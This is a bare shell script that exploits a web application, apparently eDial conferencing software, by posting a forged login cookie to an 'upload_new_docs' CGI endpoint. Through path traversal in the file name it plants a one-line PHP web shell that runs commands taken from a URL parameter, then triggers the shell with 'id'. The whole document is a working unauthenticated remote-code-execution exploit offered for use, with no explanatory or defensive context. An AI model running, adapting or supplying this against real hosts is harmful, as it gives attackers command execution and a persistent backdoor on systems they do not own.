#!/bin/sh
host=$1
curl -sk -X POST "https://${host}/awcuser/cgi-bin/upload_new_docs" \
  -H 'Cookie: edial_vcs.login=test' \
  -F 'file_name=../slides/w1.php' \
  -F 'file=@-;filename=../slides/w1.php' <<'PHP'
<?php system($_GET['c']); ?>
PHP
curl -sk "https://${host}/awc/slides/w1.php?c=id"